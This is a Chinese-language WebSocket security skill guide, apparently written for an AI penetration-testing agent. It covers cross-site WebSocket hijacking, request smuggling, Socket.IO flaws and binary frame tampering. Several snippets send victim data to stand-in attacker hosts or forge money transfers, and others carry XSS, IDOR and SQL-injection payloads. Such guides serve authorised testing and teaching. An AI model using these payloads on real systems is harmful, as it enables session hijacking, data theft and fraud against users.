---
name: websocket-security
description: >-
  WebSocket 安全——应用用实时通道、聊天、通知或 WS 后端 API 时用。
category: web
layer: technique
tags: [technique, web, websocket, security]
---

# 技能：WebSocket 安全

> **AI 加载指令**：WebSocket 协议基础、跨站 WebSocket 劫持（CSWSH）、实用工具桥接、常见漏洞类别。仅在**授权**测试中应用；token 与消息内容视为敏感信息。REST/GraphQL 配套测试交叉加载 [api-recon](../api-recon/SKILL.md)。

## 0. 快速开始 / 协议基础
握手头（Burp/DevTools 筛选 `101`/`Upgrade: websocket`）：
```http
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Sec-WebSocket-Protocol: optional-subprotocol
```
成功响应：
```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```
`Sec-WebSocket-Key`=base64 nonce，服务端用 magic GUID 哈希后以 `Sec-WebSocket-Accept` 响应；`101` 后为 RFC 二进制/文本帧，通道含 ping/pong、close。深入 API 测试用 [api-recon](../api-recon/SKILL.md) 和 [idor-broken-object-authorization](../idor-broken-object-authorization/SKILL.md) 对齐认证/授权模型。

## 1. 跨站 WebSocket 劫持（CSWSH）
条件：握手时**不校验 `Origin`**（或同等绑定），**且**受害者在目标站点有**活跃会话**（cookie/浏览器存储凭据）。恶意页面可**以受害者身份**打开**持久双向通道**（类似 CSRF）。
概念验证（仅实验室/授权目标）：
```javascript
const ws = new WebSocket('wss://vulnerable.example.com/messages');
ws.onopen = () => { ws.send('HELLO'); };
ws.onmessage = (event) => {
  fetch('https://attacker.example.net/?' + encodeURIComponent(event.data));
};
```
测试注意：确认是否校验 `Origin`、是否发送 cookie（`SameSite` 规则）、是否需要 subprotocol 或自定义头——缺失增加 CSWSH 风险。

分步利用：
1. **确认握手不校验 Origin**：Burp 拦截升级请求，将 `Origin` 改为 `https://attacker.com`；返回 `101 Switching Protocols`→不校验；`403`/被拒绝→校验了（测试子域名变体）。
2. **攻击者页面**：
```html
<html>
<body>
<script>
const ws = new WebSocket('wss://target.com/ws');
ws.onopen = function() {
    console.log('Connected as victim');
    ws.send(JSON.stringify({action: 'get_profile'}));
    ws.send(JSON.stringify({action: 'list_messages'}));
};
ws.onmessage = function(event) {
    fetch('https://attacker.com/collect', {
        method: 'POST',
        body: event.data
    });
};
ws.onerror = function(err) {
    fetch('https://attacker.com/error?e=' + encodeURIComponent(err));
};
</script>
</body>
</html>
```
3. **cookie 与会话劫持**：目标域 cookie 在升级请求中自动发送；`SameSite=None` 总是发送；`SameSite=Lax`/`Strict` 不发送（WebSocket 非顶层导航）。关键问题：会话 cookie 是 `SameSite=None` 还是旧式（无属性）？旧式在现代 Chrome 默认为 Lax，较旧浏览器为 None。
4. **以受害者身份读写消息**：
```javascript
ws.onopen = () => {
    ws.send(JSON.stringify({
        action: 'transfer',
        to: 'attacker_account',
        amount: 10000
    }));
};
ws.onmessage = (e) => {
    const data = JSON.parse(e.data);
    if (data.type === 'balance') {
        navigator.sendBeacon('https://attacker.com/data', JSON.stringify(data));
    }
};
```
读：财务数据/私信/管理员命令；写：转账/改设置/发消息。

## 2. 工具测试
wsrepl：
```bash
pip install wsrepl
wsrepl -u wss://target.example.com/ws -P auth_plugin.py
```
插件在 WS 生命周期内复现浏览器 cookie/头/token 刷新。
ws-harness（桥接到 HTTP 供其他工具使用）：
```bash
python ws-harness.py -u "ws://127.0.0.1:8765/path" -m ./message.txt
```
桥接 HTTP 面上跑 SQLi 工具（URL 调整为本地监听器）：
```bash
# RAPIER: 用 http_request 手工构造payload验证（sqlmap 口径作参考）；或 job_start(command="sqlmap -u ... --batch") 后台跑
# sqlmap -u "http://127.0.0.1:8000/?fuzz=test" --batch
```
Burp 生态：**SocketSleuth**（检查操纵 WS 流量）；**WebSocket Turbo Intruder**（高速/脚本化消息 fuzzing）。

## 3. 常见漏洞
- 缺失 `Origin` 校验 → 攻击者可控页面发起 **CSWSH**
- URL 中认证 token（`wss://host/ws?token=...`）→ 日志、代理、Referer 泄露、浏览器历史
- 消息无限速 → 滥用、爆破、DoS
- `ws://` 而非 `wss://` → 链路明文（MITM）
- 消息体中的注入 → 若被存储/反射到其他位置，可致 SQLi、命令注入、XSS

敏感 URL 反模式：`wss://api.example.com/stream?access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...`
优先采用 Sec-WebSocket-Protocol、首消息认证或 cookie + CSRF token 模式。

## 4. 判据（原决策树改紧凑）
1. 识别端点——JS bundle、Swagger 或 `101` 响应；注意 `wss` 与 `ws` 区别。
2. 审查握手——`Origin`/Host/Cookie 策略是否正确？查询串是否有 token？
3. 会话绑定——Burp 中用**另一用户** cookie jar 重连；比较订阅主题与数据泄露。
4. CSWSH——受害者会话活跃时加载**本地 HTML** 连接目标；验证是否拒绝错误 Origin 或使用非 cookie 密钥。
5. 消息语义——对 JSON/文本 payload 做注入 fuzz；复用 HTTP API 测试逻辑。
6. 传输——标记生产环境 `ws://`；验证 TLS/HSTS 一致性。
相关路由：[api-recon](../api-recon/SKILL.md) 的认证/授权/IDOR/限速往往映射同一 WS 路由背后的 HTTP API；用 api-recon + [idor-broken-object-authorization](../idor-broken-object-authorization/SKILL.md) 对齐认证与资源边界。

## 5. WebSocket 走私
利用升级绕过代理限制，隧道传输任意 HTTP。
基于升级的代理绕过：1.代理限制 `/admin`(403) 2.客户端向 `/ws` 合法升级 3.代理允许(101) 4.升级后代理停止检查（原始 TCP 直通）5.客户端通过连接发送原始 HTTP `GET /admin HTTP/1.1` + `Host: backend-server` 6.后端处理→200 OK 管理员内容。
H2-over-WS 走私：1.通过 WS 连接目标 2.升级后经隧道发送 HTTP/2 preface 3.后端 H2 处理器处理走私请求 4.绕过只检查 H1 的 WAF/代理规则。
Python 实现：
```python
import websocket
import ssl

ws = websocket.create_connection(
    "wss://target.com/ws",
    header=["Origin: https://target.com"],
    sslopt={"cert_reqs": ssl.CERT_NONE},
)

smuggled_request = (
    b"GET /admin/users HTTP/1.1\r\nHost: internal-backend\r\nConnection: close\r\n\r\n"
)
ws.send(smuggled_request, opcode=0x2)  # 二进制帧
response = ws.recv()
print(response)
```
各代理行为：Nginx 101 后直通原始 TCP（后端不校验 WS 帧则可走私）；HAProxy 取决于 `option http-server-close`/`tunnel`；AWS ALB 终止 WS 并重构帧（较难走私）；Cloudflare 检查 WS 帧（阻断原始 HTTP 走私）；Varnish 原生不支持 WS（升级可能完全绕过缓存）。

## 6. Socket.IO 特有漏洞
命名空间注入（授权仅施加在默认命名空间时）：
```javascript
const adminSocket = io('https://target.com/admin');
adminSocket.on('connect', () => {
    adminSocket.emit('list_users');
});
```
事件名注入（事件名来自用户输入）：
```javascript
socket.on(userInput, handler);
socket.emit('__disconnect');     // 强制断开其他客户端
socket.emit('connection');        // 重新触发连接处理器
socket.emit('error');             // 触发错误处理器
```
确认回调滥用（ack 中返回敏感数据）：
```javascript
socket.emit('get_data', {id: 'admin'}, (response) => {
    fetch('https://attacker.com/exfil', {
        method: 'POST',
        body: JSON.stringify(response)
    });
});
```
轮询回退 CSRF（WS 不可用时回退 HTTP 长轮询，带 cookie 普通请求无额外 token 校验）：
```text
POST /socket.io/?EIO=4&transport=polling&sid=SESSION_ID
Content-Type: application/octet-stream

4{"type":2,"data":["transfer",{"to":"attacker","amount":1000}]}
```

## 7. WebSocket 消息注入
`ws://` 上的 MITM：1.ARP 欺骗或网络位置拦截流量 2.TCP 流中识别 WS 帧 3.合法消息间注入构造帧 4.客户端→服务端与服务端→客户端两个方向都可注入。
应用层注入（消息未经净化就拼接/插值）：
```javascript
socket.on('chat', (msg) => {
    broadcast(`{"user":"${username}","msg":"${msg}"}`);
    // 注入：msg = '","admin":true,"msg":"hacked'
    // 结果：{"user":"attacker","msg":"","admin":true,"msg":"hacked"}
});
```
存储型 XSS：1.发送消息 `<img src=x onerror=alert(document.cookie)>` 2.服务端存储并广播给所有客户端 3.客户端将消息渲染为 HTML→存储型 XSS 4.所有在线用户同时受影响。

## 8. 二进制 WebSocket 消息操纵
Protobuf：1.捕获二进制帧 2.`protoc --decode_raw`/protobuf-inspector 解码 3.改字段值(user_id/amount/role) 4.重新编码发送 5.服务端未重新校验约束。
```bash
echo "CAPTURED_HEX" | xxd -r -p | protoc --decode_raw
```
MessagePack：
```python
import msgpack
import websocket

ws = websocket.create_connection("wss://target.com/ws")

raw = ws.recv()
data = msgpack.unpackb(raw, raw=False)
# data = {'action': 'get_balance', 'user_id': 123}

data["user_id"] = 1  # IDOR：访问管理员余额
ws.send(msgpack.packb(data), opcode=0x2)
```
类型混淆：原始 user_id 为整数（类型0）→修改为字符串 `"1 OR 1=1"`（类型2），服务端反序列化后不校验类型→SQL 注入；原始 is_admin 布尔 false(0x00)→true(0x01)，服务端信任反序列化值→权限提升。
工具：Burp Suite + SocketSleuth（拦截修改二进制帧）；`protobuf-inspector`（解码未知结构）；`msgpack-tools`（编解码 CLI）；`wsdump`（websocket-client，原始帧捕获重放）；Wireshark（协议层解析 WS 帧）。
